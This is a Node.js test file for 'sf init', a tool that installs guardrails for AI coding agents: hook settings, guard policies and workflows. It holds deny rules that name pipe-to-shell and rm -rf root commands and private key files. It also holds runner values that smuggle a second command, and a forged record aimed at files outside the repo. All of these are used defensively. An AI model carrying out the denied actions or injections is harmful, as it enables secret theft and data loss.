// sf init, ported from harness-starter 3.4.0 (test/init.test.mjs). Its upgrade notes between harness-starter releases and
// its released-hash history do not apply here: sf 1.0 does not migrate a harness-starter install.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { chmodSync, cpSync, existsSync, mkdirSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import path from "node:path";
import { test } from "node:test";
import { BUILTIN_RULES, claudeReadDenyRules, DEFAULT_POLICY, evaluate, loadPolicy, PROTECTED_FLOOR } from "../lib/policy.mjs";
import { DEFAULT_REVIEW_CONFIG } from "../lib/review.mjs";
import { hashOf, installScaffold, MANAGED_PATHS } from "../lib/scaffold.mjs";
import { COMMANDS } from "../command-table.mjs";
import { GIT_TEST_OPTIONS, makeTempDir, readFile, runNode, SF_BIN, writeFile } from "./helpers.mjs";

const TEMPLATES = path.join(import.meta.dirname, "..", "templates");
const TEMPLATE = path.join(TEMPLATES, "harness");
const VERSION = JSON.parse(readFileSync(path.join(import.meta.dirname, "..", "package.json"), "utf8")).version;
const NAMED = ["--name", "Acme", "--description", "Does things"];
const WORKFLOW = ".github/workflows/harness-check.yml";

const sf = (cwd, args, options = {}) => runNode(SF_BIN, { cwd, args, ...options });
const init = (dir, args = [], env) => sf(dir, ["init", ...args], { env });
const git = (dir, ...args) => spawnSync("git", [...GIT_TEST_OPTIONS, ...args], { cwd: dir, encoding: "utf8" });
const readHarness = (dir) => JSON.parse(readFile(dir, ".sf-harness.json"));
const writeHarness = (dir, harness) => writeFile(dir, ".sf-harness.json", JSON.stringify(harness));

function repo(lockfile = "pnpm-lock.yaml") {
  const dir = makeTempDir();
  git(dir, "init", "-q");
  if (lockfile) writeFile(dir, lockfile, "");
  return dir;
}

function installed(args = [], lockfile) {
  const dir = repo(lockfile);
  const result = init(dir, [...NAMED, ...args]);
  assert.equal(result.status, 0, result.output);
  return dir;
}

const filesUnder = (dir) =>
  readdirSync(dir, { recursive: true })
    .map((entry) => entry.split(path.sep).join("/"))
    .filter((entry) => !entry.startsWith(".git/") && statSync(path.join(dir, entry)).isFile());

// A runner that finds this checkout's sf on PATH, so the seeded commands can really run.
function runnableSf() {
  const bin = makeTempDir();
  writeFileSync(path.join(bin, "sf"), `#!/bin/sh\nexec "${process.execPath}" "${SF_BIN}" "$@"\n`);
  chmodSync(path.join(bin, "sf"), 0o755);
  return { args: ["--runner", "env"], env: { PATH: `${bin}${path.delimiter}${process.env.PATH}` } };
}

test("sf init seeds a .gitignore and never changes an existing one", () => {
  assert.match(readFile(installed(), ".gitignore"), /^node_modules\/$/m);
  const dir = repo();
  writeFile(dir, ".gitignore", "dist/\n");
  assert.equal(init(dir, NAMED).status, 0);
  assert.equal(init(dir, ["--update", "--force"]).status, 0);
  assert.equal(readFile(dir, ".gitignore"), "dist/\n");
});

// 7-6-sf-init:AC-1
test("an empty pnpm repo gets the docs tree, policies, settings and workflows, and check docs passes", () => {
  const dir = repo();
  const result = init(dir, NAMED);
  assert.equal(result.status, 0, result.output);
  for (const file of ["AGENTS.md", "CLAUDE.md", "ARCHITECTURE.md", "docs/TESTING.md", "docs/prompts/review-agent.md", "docs/prompts/review-adversarial.md", "harness.guard.json", "harness.review.json", ".claude/settings.json", ".github/pull_request_template.md", ".github/CODEOWNERS", WORKFLOW]) {
    assert.ok(existsSync(path.join(dir, file)), `${file} missing`);
  }
  assert.ok(!existsSync(path.join(dir, "scripts")));
  assert.ok(!existsSync(path.join(dir, ".claude/skills")));
  const agents = readFile(dir, "AGENTS.md");
  assert.match(agents, /^# Acme — Agent Guide/);
  assert.match(agents, /Does things/);
  const check = sf(dir, ["check", "docs"]);
  assert.equal(check.status, 0, check.output);
});

test("the day-one scaffold is exactly these files, with no leftover marker", () => {
  const dir = installed();
  assert.deepEqual(filesUnder(dir).sort(), [
    ".claude/settings.json", ".github/CODEOWNERS", ".github/pull_request_template.md", WORKFLOW, ".gitignore", ".sf-harness.json",
    "AGENTS.md", "ARCHITECTURE.md", "CLAUDE.md", "docs/OWNERSHIP.md", "docs/RATCHET.md", "docs/SECURITY.md", "docs/TESTING.md",
    "docs/decisions/TEMPLATE.md", "docs/decisions/index.md", "docs/product-specs/TEMPLATE.md", "docs/product-specs/index.md",
    "docs/prompts/README.md", "docs/prompts/review-adversarial.md", "docs/prompts/review-agent.md", "harness.guard.json",
    "harness.models.json", "harness.review.json", "pnpm-lock.yaml",
  ].sort());
  assert.doesNotMatch(readFile(dir, "AGENTS.md"), /<!-- PRESET_DOCS -->|_fill in_/);
});

// 7-6-sf-init:AC-1
test("every command in the installed files is the runner followed by a known sf command", () => {
  const dir = installed();
  let commands = 0;
  for (const file of filesUnder(dir)) {
    const text = readFile(dir, file);
    assert.doesNotMatch(text, /node [^\n]*scripts\/|\{\{(RUN|LOCKFILE|PROJECT_\w+|INIT_DATE)\}\}/, file);
    for (const [, before, first, second] of text.matchAll(/(.{0,10})\bsf (check|verify|hook|init|metrics|models|git-hooks|scan-secrets)\b(?: ([a-z-]+))?/g)) {
      assert.match(before, /pnpm exec $/, `${file}: ${before}sf ${first}`);
      assert.ok(COMMANDS.has(`${first} ${second}`) || COMMANDS.has(first), `${file}: sf ${first} ${second}`);
      commands++;
    }
  }
  assert.ok(commands > 30, String(commands));
});

// 7-6-sf-init:AC-1
test("the runner follows the lockfile, and without one it is npx with a note", () => {
  for (const [lockfile, command] of [["package-lock.json", "npx --no-install sf verify"], ["yarn.lock", "yarn sf verify"]]) {
    assert.ok(readFile(installed([], lockfile), "docs/TESTING.md"));
    assert.match(readFile(installed([], lockfile), "AGENTS.md"), new RegExp(command));
  }
  const dir = repo(null);
  const result = init(dir, NAMED);
  assert.match(readFile(dir, "AGENTS.md"), /npx --no-install sf verify/);
  assert.match(result.stdout, /No lockfile found/);
});

test("--runner overrides detection, survives an update and refuses anything but a plain prefix", () => {
  const dir = installed(["--runner", "mise exec -- pnpm exec"]);
  assert.equal(init(dir, ["--update"]).status, 0);
  assert.match(readFile(dir, WORKFLOW), /mise exec -- pnpm exec sf verify/);
  for (const runner of ["@x", "-x", "=x", 'pnpm "exec"', "pnpm; true", "true #", "a\nb"]) {
    const result = init(repo(), [...NAMED, "--runner", runner]);
    assert.equal(result.status, 2, runner);
  }
});

test("the seeded settings wire the guard, the Stop hook, the read denials and the packaged plugin", () => {
  const settings = JSON.parse(readFile(installed(), ".claude/settings.json"));
  const [entry] = settings.hooks.PreToolUse;
  for (const tool of ["Bash", "Read", "Grep", "Edit", "MultiEdit", "Write", "NotebookEdit", "Agent", "Task"]) assert.ok(entry.matcher.split("|").includes(tool), `${tool} not hooked`);
  assert.match(entry.hooks[0].command, /^\[ -n "\$CLAUDE_PROJECT_DIR" \] && cd "\$CLAUDE_PROJECT_DIR" && \{ pnpm exec sf hook pretool; sf_status=\$\?; .*\[ \$sf_status -eq 0 \]; \} \|\| exit 2$/);
  assert.equal(entry.hooks[0].onFailure, "block", "a hook that cannot run must block the call");
  assert.equal(settings.hooks.Stop[0].hooks[0].command, 'cd "$CLAUDE_PROJECT_DIR" && pnpm exec sf hook stop');
  assert.equal(settings.hooks.SessionStart[0].hooks[0].command, 'cd "$CLAUDE_PROJECT_DIR" && pnpm exec sf hook session');
  assert.equal(settings.hooks.UserPromptSubmit[0].hooks[0].command, 'cd "$CLAUDE_PROJECT_DIR" && pnpm exec sf hook prompt');
  assert.deepEqual(settings.env, { CLAUDE_CODE_EXPERIMENTAL_AGENT_TEAMS: "1" }, "a first install turns agent teams on; sf init --teams off leaves them off");
  assert.deepEqual(settings.permissions.deny, claudeReadDenyRules(DEFAULT_POLICY.sensitivePaths));
  assert.deepEqual(settings.extraKnownMarketplaces["software-factory"].source, { source: "directory", path: "./node_modules/sf-harness" });
  assert.deepEqual(settings.enabledPlugins, { "sf@software-factory": true });
});

// The template before format version 1, filled for pnpm: every list written out in full.
const LEGACY_TEMPLATE_GUARD = {
  sensitivePaths: [".env", ".env.*", "!.env.example", "secrets/", "*.pem", "*.key", "id_rsa", "id_dsa", "id_ecdsa", "id_ed25519"],
  protectedBranches: ["main", "master"],
  deniedCommands: ["force-push", "push-protected-branch", "no-verify", "pipe-to-shell", "rm-rf-root", "approval-labels", "ci-rerun"],
  selfProtected: [
    ".claude/", "!.claude/worktrees/**", "!.claude/plans/**", ".claude/worktrees/**/.claude/", ".claude/worktrees/**/.github/workflows/",
    ".claude/worktrees/**/docs/MATURITY.md", "harness.guard.json", "harness.review.json", ".sf-harness.json", ".cursorignore", ".git/hooks/",
    ".git/config", ".github/workflows/", "docs/MATURITY.md", "node_modules/@stadniuk-roman/", "package.json", "pnpm-lock.yaml", ".npmrc",
    ".yarnrc.yml", ".pnpmfile.cjs", "pnpm-workspace.yaml",
  ],
};

// What the template adds for the package beyond the defaults: other workspaces' installs and the pnpm store.
const PIN_PATHS = ["**/node_modules/sf-harness/", "**/node_modules/sf-harness-core/", "node_modules/.pnpm/sf-harness*/"];

test("the seeded guard is format version 1 and adds the version pin and what installs it", () => {
  const additions = (...lockfiles) => [...DEFAULT_POLICY.selfProtected.filter((entry) => entry !== "node_modules/@stadniuk-roman/"), ...PIN_PATHS, "package.json", ...lockfiles, ".npmrc", ".yarnrc.yml", ".pnpmfile.cjs", "pnpm-workspace.yaml"];
  const dir = installed();
  const { $comment, ...guard } = JSON.parse(readFile(dir, "harness.guard.json"));
  assert.ok($comment);
  assert.deepEqual(guard, { version: 1, deniedCommands: [...BUILTIN_RULES], selfProtected: additions("pnpm-lock.yaml") });
  assert.deepEqual(JSON.parse(readFile(installed([], null), "harness.guard.json")).selfProtected, additions("pnpm-lock.yaml", "package-lock.json", "yarn.lock"));
  const { policy, problems } = loadPolicy(dir);
  assert.deepEqual(problems, []);
  for (const file of ["package.json", "pnpm-lock.yaml", ".npmrc", ".yarnrc.yml", ".pnpmfile.cjs", "pnpm-workspace.yaml", ".sf-harness.json", "node_modules/sf-harness/bin/sf.mjs", "node_modules/sf-harness-core/lib/policy.mjs"]) {
    assert.equal(evaluate(policy, { kind: "write", value: file }, { root: dir, cwd: dir }).decision, "ask", file);
  }
  assert.doesNotMatch(sf(dir, ["check", "docs"]).output, /harness\.guard\.json/);
});

test("the SECURITY.md template documents every built-in rule id, the defaults and the floor", () => {
  const security = readFileSync(path.join(TEMPLATE, "docs/SECURITY.md"), "utf8");
  const policySection = security.slice(security.indexOf("## Guardrail policy"), security.indexOf("### Guardrail limits"));
  for (const word of [...BUILTIN_RULES, ...PROTECTED_FLOOR, ...DEFAULT_POLICY.sensitivePaths, ...DEFAULT_POLICY.protectedBranches, "`version`", "`$schema`"]) {
    assert.ok(policySection.includes(`\`${word.replace(/^`|`$/g, "")}\``), word);
  }
});

test("the template read as legacy (version line removed, or an older sf) keeps every default and built-in rule", () => {
  const dir = installed();
  writeFile(dir, "harness.guard.json", readFile(dir, "harness.guard.json").replace(/^\s*"version": 1,\n/m, ""));
  const { policy, problems, legacy } = loadPolicy(dir);
  assert.equal(legacy, true);
  assert.deepEqual(problems, []);
  assert.deepEqual(policy.deniedCommands, [...BUILTIN_RULES]);
  assert.deepEqual(policy.sensitivePaths, DEFAULT_POLICY.sensitivePaths);
  assert.deepEqual(policy.protectedBranches, DEFAULT_POLICY.protectedBranches);
  const write = (file) => evaluate(policy, { kind: "write", value: file }, { root: dir, cwd: dir }).decision;
  for (const file of [...GUARDED_FILES, "pnpm-lock.yaml"]) assert.equal(write(file), "ask", file);
  for (const file of UNGUARDED_FILES) assert.equal(write(file), "allow", file);
});

// Paths that the current template guards, and paths the defaults re-include or never name.
const GUARDED_FILES = [
  ".github/workflows/x.yml", ".claude/agents/x.md", ".claude/settings.json", ".claude/skills/x/SKILL.md", "harness.guard.json",
  "harness.review.json", ".sf-harness.json", ".cursorignore", ".git/hooks/pre-push", ".git/config",
  ".claude/worktrees/w/.claude/settings.json", ".claude/worktrees/w/.github/workflows/ci.yml",
  "node_modules/sf-harness/bin/sf.mjs", "node_modules/sf-harness-core/lib/policy.mjs", "package.json", ".npmrc", ".yarnrc.yml", ".pnpmfile.cjs", "pnpm-workspace.yaml",
];
const UNGUARDED_FILES = [".claude/worktrees/w/src/app.ts", ".claude/plans/plan.md", "src/app.ts", "docs/notes.md"];

// Guarded by older templates for files sf no longer ships.
const RETIRED_ENTRIES = [".claude/worktrees/**/docs/MATURITY.md", "docs/MATURITY.md"];

test("the version 1 template keeps the effective policy of the legacy template, minus retired files, and adds guard-package and the model policy files", () => {
  const legacyDir = makeTempDir();
  writeFile(legacyDir, "harness.guard.json", JSON.stringify(LEGACY_TEMPLATE_GUARD));
  const before = loadPolicy(legacyDir);
  const dir = installed();
  const after = loadPolicy(dir);
  assert.deepEqual(before.problems, []);
  assert.deepEqual(after.problems, []);
  assert.equal(before.legacy, true);
  assert.equal(after.legacy, false);
  const { selfProtected: selfProtectedBefore, ...restBefore } = before.policy;
  const { selfProtected: selfProtectedAfter, ...restAfter } = after.policy;
  assert.deepEqual(restAfter, { ...restBefore, deniedCommands: [...restBefore.deniedCommands, "guard-package"] });
  const ADDED_AFTER = { "node_modules/@stadniuk-roman/": ["node_modules/sf-harness/", "node_modules/sf-harness-core/", ...PIN_PATHS], "harness.review.json": ["harness.review.json", "harness.models.json"], ".git/config": [".git/config", ".git/sf/"] };
  const renamed = (entry) => ADDED_AFTER[entry] ?? [entry];
  assert.deepEqual(selfProtectedAfter, [...DEFAULT_POLICY.selfProtected, ...selfProtectedBefore.filter((entry) => !RETIRED_ENTRIES.includes(entry)).flatMap(renamed)]);
  for (const file of [...GUARDED_FILES, ...UNGUARDED_FILES, "pnpm-lock.yaml"].filter((file) => !file.startsWith("node_modules/"))) {
    const decide = (policy) => evaluate(policy, { kind: "write", value: file }, { root: dir, cwd: dir }).decision;
    assert.equal(decide(after.policy), decide(before.policy), file);
  }
});

test("the seeded review config follows the built-in defaults", () => {
  const { $comment, ...review } = JSON.parse(readFileSync(path.join(TEMPLATE, "harness.review.json"), "utf8"));
  assert.ok($comment);
  assert.deepEqual(review, DEFAULT_REVIEW_CONFIG);
});

test("without name and description outside a TTY the placeholders stay and a TODO is printed", () => {
  const dir = repo();
  const result = init(dir);
  assert.equal(result.status, 0, result.output);
  assert.match(readFile(dir, "AGENTS.md"), /\{\{PROJECT_NAME\}\}/);
  assert.match(result.stdout, /Fill \{\{PROJECT_NAME\}\}/);
});

// 7-6-sf-init:AC-2
test("an existing AGENTS.md and settings.json are kept, listed as skipped, with a merge note for the settings", () => {
  const dir = repo();
  writeFile(dir, "AGENTS.md", "# My map\n");
  writeFile(dir, ".claude/settings.json", '{ "permissions": {} }\n');
  const result = init(dir, NAMED);
  assert.equal(result.status, 0, result.output);
  assert.equal(readFile(dir, "AGENTS.md"), "# My map\n");
  assert.equal(readFile(dir, ".claude/settings.json"), '{ "permissions": {} }\n');
  assert.match(result.stdout, /= AGENTS\.md/);
  assert.match(result.stdout, /= \.claude\/settings\.json/);
  assert.match(result.stdout, /Existing \.claude\/settings\.json kept/);
  assert.match(result.stdout, /"onFailure": "block"/);
  assert.match(result.stdout, /pnpm exec sf hook stop/);
  assert.match(result.stdout, /enabledPlugins/);
});

test("a fresh install prints no settings note; an existing CLAUDE.md gets the import once", () => {
  assert.doesNotMatch(init(repo(), NAMED).stdout, /settings\.json kept/);
  const dir = repo();
  writeFile(dir, "CLAUDE.md", "# Old instructions\n");
  init(dir, NAMED);
  init(dir, NAMED);
  const claude = readFile(dir, "CLAUDE.md");
  assert.match(claude, /^# Old instructions/);
  assert.equal(claude.match(/@AGENTS\.md/g).length, 1);
});

test("the install records its version and the hashes of the managed workflows only", () => {
  const dir = installed();
  const harness = readHarness(dir);
  assert.equal(harness.sf, VERSION);
  assert.deepEqual(Object.keys(harness.managed), [WORKFLOW]);
  assert.equal(harness.managed[WORKFLOW], hashOf(readFile(dir, WORKFLOW)));
});

// Simulates an install made from an older template: the file on disk is the old version, recorded as installed.
function installedWithOldWorkflow(content = "name: old\n") {
  const dir = installed();
  const harness = readHarness(dir);
  harness.managed[WORKFLOW] = hashOf(content);
  writeHarness(dir, harness);
  writeFile(dir, WORKFLOW, content);
  return dir;
}

// 7-6-sf-init:AC-3
test("--update replaces an untouched workflow, CRLF checkouts included", () => {
  const dir = installedWithOldWorkflow();
  const current = readFile(installed(), WORKFLOW);
  writeFile(dir, WORKFLOW, "name: old\r\n");
  const result = init(dir, ["--update"]);
  assert.equal(result.status, 0, result.output);
  assert.equal(readFile(dir, WORKFLOW), current);
  assert.match(result.stdout, /\^ \.github\/workflows\/harness-check\.yml/);
  assert.doesNotMatch(result.stdout, /SECURITY: /);
  assert.equal(readHarness(dir).managed[WORKFLOW], hashOf(current));
  writeFile(dir, WORKFLOW, current.replace(/\n/g, "\r\n"));
  assert.doesNotMatch(init(dir, ["--update"]).stdout, /harness-check\.yml/);
});

// 7-6-sf-init:AC-3
test("--update keeps an edited workflow with a SECURITY note; --force replaces it and keeps a .bak", () => {
  const dir = installedWithOldWorkflow();
  writeFile(dir, WORKFLOW, "name: old\n# my edit\n");
  const kept = init(dir, ["--update"]);
  assert.equal(readFile(dir, WORKFLOW), "name: old\n# my edit\n");
  assert.match(kept.stdout, /edited locally, NOT updated[\s\S]*! \.github\/workflows\/harness-check\.yml/);
  assert.match(kept.stdout, /SECURITY: \.github\/workflows\/harness-check\.yml/);
  assert.equal(readHarness(dir).managed[WORKFLOW], hashOf("name: old\n"), "the baseline survives, so the edit stays detected");
  const forced = init(dir, ["--update", "--force"]);
  assert.equal(readFile(dir, `${WORKFLOW}.bak`), "name: old\n# my edit\n");
  assert.equal(readFile(dir, WORKFLOW), readFile(installed(), WORKFLOW));
  assert.match(forced.stdout, /\(forced, old copy in/);
});

test("a plain init never overwrites a managed file, even an untouched outdated one", () => {
  const dir = installedWithOldWorkflow();
  init(dir, NAMED);
  assert.equal(readFile(dir, WORKFLOW), "name: old\n");
  assert.equal(readHarness(dir).managed[WORKFLOW], hashOf("name: old\n"));
});

test("a missing or corrupt .sf-harness.json means unknown baselines: nothing is overwritten", () => {
  for (const damage of [(dir) => rmSync(path.join(dir, ".sf-harness.json")), (dir) => writeFile(dir, ".sf-harness.json", "{ nope")]) {
    const dir = installed();
    damage(dir);
    writeFile(dir, WORKFLOW, "name: unknown\n");
    const result = init(dir, ["--update"]);
    assert.equal(result.status, 0, result.output);
    assert.equal(readFile(dir, WORKFLOW), "name: unknown\n");
    assert.match(result.stdout, /! \.github\/workflows\/harness-check\.yml/);
    assert.deepEqual(Object.keys(readHarness(dir).managed), []);
  }
});

test("--update deletes an untouched retired workflow and keeps reporting an edited one", () => {
  for (const retired of MANAGED_PATHS.filter((file) => file !== WORKFLOW)) {
    for (const edited of [false, true]) {
      const dir = installed();
      const harness = readHarness(dir);
      harness.managed[retired] = hashOf("name: retired\n");
      writeHarness(dir, harness);
      writeFile(dir, retired, edited ? "edited\n" : "name: retired\n");
      const update = () => installScaffold({ templatesDir: TEMPLATES, target: dir, version: VERSION, update: true, today: "2026-01-01" });
      const report = update();
      assert.equal(existsSync(path.join(dir, retired)), edited, retired);
      assert.deepEqual(report.removed, edited ? [] : [retired]);
      if (!edited) continue;
      assert.deepEqual(update().edited, [{ file: retired, orphaned: true }]);
      rmSync(path.join(dir, retired));
      update();
      assert.equal(readHarness(dir).orphaned, undefined);
    }
  }
});

test("--update says to delete an edited retired workflow that calls a removed command", () => {
  const dir = installed();
  const harness = readHarness(dir);
  const retired = MANAGED_PATHS.filter((file) => file !== WORKFLOW);
  for (const file of retired) {
    harness.managed[file] = hashOf("name: retired\n");
    writeFile(dir, file, "edited\n");
  }
  writeHarness(dir, harness);
  const { stdout } = init(dir, ["--update"]);
  for (const name of ["doc-gardening", "evals"]) assert.match(stdout, new RegExp(`${name}\\.yml \\(no longer in the template: it calls a command removed in sf 1\\.0\\.0: delete it\\)`));
  assert.match(stdout, /metrics\.yml \(no longer in the template: delete it when you no longer need it\)/);
});

test("a forged .sf-harness.json deletes nothing and its invalid values are ignored", () => {
  const dir = installed();
  const outside = makeTempDir();
  writeFile(outside, "victim", "x\n");
  writeFile(dir, "src/app.js", "x\n");
  writeFile(dir, ".github/workflows/deploy.yml", "x\n");
  const forged = readHarness(dir);
  for (const file of ["src/app.js", ".github/workflows/deploy.yml", path.relative(dir, path.join(outside, "victim"))]) forged.managed[file] = hashOf("x\n");
  forged.managed["harness.guard.json"] = hashOf(readFile(dir, "harness.guard.json"));
  forged.runner = "true #";
  forged.preset = "nextjs";
  writeHarness(dir, forged);
  assert.equal(init(dir, ["--update"]).status, 0);
  for (const file of ["src/app.js", ".github/workflows/deploy.yml", "harness.guard.json"]) assert.ok(existsSync(path.join(dir, file)), file);
  assert.ok(existsSync(path.join(outside, "victim")));
  assert.equal(readHarness(dir).runner, undefined);
  assert.ok(!("preset" in readHarness(dir)), "a preset recorded by an older sf is dropped");
});

test("--update prints a runner that differs from the lockfile's and a change of runner", () => {
  const dir = installed();
  assert.doesNotMatch(init(dir, ["--update"]).stdout, /Runner/);
  const forged = readHarness(dir);
  writeHarness(dir, { ...forged, runner: "true" });
  assert.match(init(dir, ["--update"]).stdout, /Runner: "true" \(recorded in \.sf-harness\.json\), not "pnpm exec"/);
  assert.match(init(dir, ["--update", "--runner", "yarn"]).stdout, /Runner changed: "true" to "yarn"/);
});

test("CLAUDE.md that is the same file as AGENTS.md gets no import", () => {
  for (const [file, link] of [["AGENTS.md", "CLAUDE.md"], ["CLAUDE.md", "AGENTS.md"]]) {
    const dir = repo();
    writeFile(dir, file, "# Mine\n");
    symlinkSync(file, path.join(dir, link));
    const result = init(dir, NAMED);
    assert.equal(result.status, 0, result.output);
    assert.equal(readFile(dir, file), "# Mine\n");
  }
});

test("nothing is written through a symlink that leaves the target", () => {
  const outside = makeTempDir();
  const dir = repo();
  symlinkSync(outside, path.join(dir, "docs"));
  symlinkSync(outside, path.join(dir, ".github"));
  symlinkSync(path.join(outside, "record"), path.join(dir, ".sf-harness.json"));
  const result = init(dir, NAMED);
  assert.deepEqual(readdirSync(outside), []);
  assert.equal(result.status, 1, result.output);
  assert.match(result.stderr, /guard settings or workflows were not written[\s\S]*\.github\//);
  assert.match(result.stdout, /Refused[\s\S]*docs\/TESTING\.md/);
  assert.match(result.stdout, /! \.sf-harness\.json/);
});

test("--update --force writes through neither a symlinked workflow nor a symlinked .bak", () => {
  for (const linked of [WORKFLOW, `${WORKFLOW}.bak`]) {
    const dir = installedWithOldWorkflow();
    const outside = path.join(makeTempDir(), "file");
    writeFileSync(outside, "outside\n");
    if (linked === WORKFLOW) rmSync(path.join(dir, WORKFLOW));
    else writeFile(dir, WORKFLOW, "name: mine\n");
    symlinkSync(outside, path.join(dir, linked));
    const result = init(dir, ["--update", "--force"]);
    assert.equal(result.status, 1, result.output);
    assert.equal(readFileSync(outside, "utf8"), "outside\n", linked);
    assert.match(result.stdout, /Refused/);
    if (linked !== WORKFLOW) assert.equal(readFile(dir, WORKFLOW), "name: mine\n", "no replacement without a backup");
  }
});

test("--git-hooks does not write through a symlinked hook", () => {
  const dir = repo();
  const outside = path.join(makeTempDir(), "hook");
  writeFileSync(outside, "#!/bin/sh\n# Installed by sf init\n");
  mkdirSync(path.join(dir, ".git/hooks"), { recursive: true });
  symlinkSync(outside, path.join(dir, ".git/hooks/pre-commit"));
  init(dir, [...NAMED, "--git-hooks"]);
  assert.equal(readFileSync(outside, "utf8"), "#!/bin/sh\n# Installed by sf init\n");
});

test("a file as the target, or below it, is refused with exit 2", () => {
  const file = path.join(makeTempDir(), "file");
  writeFileSync(file, "x");
  for (const target of [file, path.join(file, "below")]) {
    const result = init(makeTempDir(), [target, ...NAMED]);
    assert.equal(result.status, 2, result.output);
    assert.match(result.stderr, /is not a directory/);
    assert.doesNotMatch(result.stderr, /\n\s+at /);
  }
});

test("--update without --name reports nothing differing on a current install, even on a later day", () => {
  const dir = installed();
  assert.doesNotMatch(init(dir, ["--update"]).stdout, /differ from the current template/);
  const later = installScaffold({ templatesDir: TEMPLATES, target: dir, version: VERSION, update: true, today: "2099-01-01" });
  assert.deepEqual(later.differs, []);
});

test("the workflow installs with the lockfile frozen on Yarn 1 and Yarn Berry", () => {
  const dir = installed([], "yarn.lock");
  const bin = makeTempDir();
  writeFile(bin, "yarn", '#!/bin/sh\nif [ "$1" = --version ]; then echo "$YARN_VERSION"; else echo "$@" >> "$YARN_LOG"; fi\n');
  writeFile(bin, "corepack", "#!/bin/sh\n");
  for (const name of ["yarn", "corepack"]) chmodSync(path.join(bin, name), 0o755);
  writeFile(dir, "package.json", '{ "devDependencies": { "sf-harness": "1" } }');
  let blocks = 0;
  for (const workflow of [WORKFLOW]) {
    for (const [, body] of readFile(dir, workflow).matchAll(/run: \|\n((?:          .*\n)+)/g)) {
      if (!body.includes("yarn install")) continue;
      blocks++;
      for (const [version, expected] of [
        ["1.22.22", "install --frozen-lockfile"],
        ["4.1.0", "install --immutable"],
      ]) {
        const log = path.join(makeTempDir(), "log");
        const run = spawnSync("bash", ["-e", "-c", body], { cwd: dir, encoding: "utf8", env: { ...process.env, PATH: `${bin}${path.delimiter}${process.env.PATH}`, YARN_VERSION: version, YARN_LOG: log } });
        assert.equal(run.status, 0, run.stderr);
        assert.equal(readFileSync(log, "utf8").trim(), expected, `${workflow} on yarn ${version}`);
      }
    }
  }
  assert.equal(blocks, 1);
});

test("a first install names no registry, scope or token", () => {
  for (const lockfile of ["yarn.lock", "pnpm-lock.yaml"]) {
    const dir = repo(lockfile);
    assert.doesNotMatch(init(dir, NAMED).stdout, /npm\.pkg\.github\.com|stadniuk-roman|NODE_AUTH_TOKEN|read:packages|npmAuthToken|\.yarnrc\.yml/, lockfile);
    assert.doesNotMatch(readFile(dir, "docs/SECURITY.md"), /npmAuthToken|NODE_AUTH_TOKEN/, lockfile);
  }
});

test("an install that still uses the old scope gets one note per file to change, and no file is changed", () => {
  const dir = installed();
  const files = {
    "package.json": '{ "devDependencies": { "@stadniuk-roman/sf": "0.9.0" } }\n',
    ".npmrc": "@stadniuk-roman:registry=https://npm.pkg.github.com\n//npm.pkg.github.com/:_authToken=${NODE_AUTH_TOKEN}\n",
    ".yarnrc.yml": 'npmScopes:\n  stadniuk-roman:\n    npmRegistryServer: "https://npm.pkg.github.com"\n',
    ".claude/settings.json": '{ "extraKnownMarketplaces": { "software-factory": { "source": { "source": "directory", "path": "./node_modules/@stadniuk-roman/sf" } } }, "enabledPlugins": { "sf@software-factory": true } }\n',
  };
  for (const [file, content] of Object.entries(files)) writeFile(dir, file, content);
  const { stdout, status } = init(dir, ["--update"]);
  assert.equal(status, 0, stdout);
  assert.match(stdout, /@stadniuk-roman\/sf is now sf-harness on npmjs\.com\. Change these files yourself/);
  assert.match(stdout, /> package\.json: remove the dependency "@stadniuk-roman\/sf" .*and add "sf-harness" in its place/);
  assert.match(stdout, /> \.npmrc: delete the "@stadniuk-roman:registry" line/);
  assert.match(stdout, /> \.yarnrc\.yml: delete the npmScopes entry "stadniuk-roman"/);
  assert.match(stdout, /> GitHub: the NODE_AUTH_TOKEN .*no longer needed/);
  assert.match(stdout, /> \.claude\/settings\.json: change the "software-factory" marketplace path from \.\/node_modules\/@stadniuk-roman\/sf to \.\/node_modules\/sf-harness/);
  assert.match(stdout, /package\.json does not depend on sf\. Install it: pnpm add -D -E sf-harness@/);
  for (const [file, content] of Object.entries(files)) assert.equal(readFile(dir, file), content, file);
});

test("an install on the new name gets no old-scope note, and an unrelated .npmrc is left alone", () => {
  const dir = installed();
  writeFile(dir, "package.json", `{ "devDependencies": { "sf-harness": "${VERSION}" } }\n`);
  writeFile(dir, ".npmrc", "save-exact=true\n");
  assert.doesNotMatch(init(dir, ["--update"]).stdout, /stadniuk-roman|is now sf-harness/);
});

test("--update reports differing project files, adds missing ones and prints no first-install TODOs", () => {
  const dir = installed();
  writeFile(dir, "docs/SECURITY.md", "locally edited\n");
  rmSync(path.join(dir, "docs/RATCHET.md"));
  rmSync(path.join(dir, ".github/CODEOWNERS"));
  const result = init(dir, ["--update", ...NAMED]);
  assert.equal(readFile(dir, "docs/SECURITY.md"), "locally edited\n");
  assert.match(result.stdout, /~ docs\/SECURITY\.md/);
  assert.doesNotMatch(result.stdout, /~ docs\/TESTING\.md/);
  assert.match(result.stdout, /\+ docs\/RATCHET\.md/);
  assert.match(result.stdout, /\+ \.github\/CODEOWNERS/);
  assert.doesNotMatch(result.stdout, /Add the build and run commands/);
});

test("--update on a current install prints no merge notes", () => {
  const result = init(installed(), ["--update"]);
  assert.doesNotMatch(result.stdout, /Merge by hand/);
});

test("--update names the verify section and the skill routing rule that kept files lack", () => {
  const dir = installed();
  writeFile(dir, "docs/TESTING.md", "# Testing\n");
  writeFile(dir, "AGENTS.md", "# Agent Guide\n");
  const { stdout } = init(dir, ["--update"]);
  assert.match(stdout, /> docs\/TESTING\.md: add the "Verifying a change" section .*pnpm exec sf verify/);
  assert.match(stdout, /> AGENTS\.md: add the operating rule "Start from the matching skill"/);
});

test("--update names the changes to merge into kept files that predate them", () => {
  const dir = installed();
  writeFile(dir, ".github/pull_request_template.md", "## What\n");
  writeFile(dir, "harness.guard.json", "{}\n");
  writeFile(dir, ".claude/settings.json", '{ "hooks": { "Stop": [{ "hooks": [{ "command": "pnpm exec sf hook stop" }] }] } }\n');
  writeFile(dir, "docs/TESTING.md", "# Testing\n");
  writeFile(dir, "AGENTS.md", "# Agents\n");
  const { stdout } = init(dir, ["--update"]);
  assert.match(stdout, /> \.github\/pull_request_template\.md: add the "Implements" section/);
  assert.match(stdout, /> AGENTS\.md: add the operating rule "When the task ends, report once"/);
  assert.deepEqual(proposedGuard(stdout), { version: 1 });
